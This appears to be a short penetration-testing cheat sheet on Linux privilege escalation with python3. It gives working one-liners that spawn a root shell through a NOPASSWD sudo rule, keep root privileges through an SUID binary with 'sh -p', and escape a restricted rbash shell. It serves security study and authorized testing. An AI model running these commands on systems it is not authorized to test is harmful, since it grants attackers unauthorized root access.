# Privilege Escalation: python3

* **How it works:** Python is a programming language whose built-in `os` module can directly execute operating system commands and spawn shells.
* **When to use (Use Case):**
  * **Sudo Use Case:** When `sudo -l` shows `(ALL : ALL) NOPASSWD: /usr/bin/python3` (admin allowed running Python scripts as root).
  * **SUID Use Case:** When `linpeas.sh` or `find / -perm -4000 2>/dev/null` shows `python3` has the SUID bit (`-rwsr-xr-x`) owned by root.
  * **Shell Escape / PTY Upgrade Use Case:** When you are inside a restricted shell (`rbash`) or a dumb reverse shell and need a proper interactive shell.

---

### 1. Sudo Method (Gain Root via `sudo`)
* **Use Case:** You have `sudo` permission on `python3` without a password.
```bash
sudo python3 -c 'import os; os.system("/bin/sh")'
```

### 2. SUID Method (Gain Root via SUID Bit)
* **Use Case:** The `python3` binary has SUID permission (`4755`) set by root. Using `os.execl` with `"-p"` keeps the effective root UID intact.
```bash
./python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

### 3. Restricted Shell Escape (`rbash` Bypass)
* **Use Case:** You are trapped in a restricted shell and want to break out into a normal shell as your current user.
```bash
python3 -c 'import os; os.system("/bin/sh")'
```
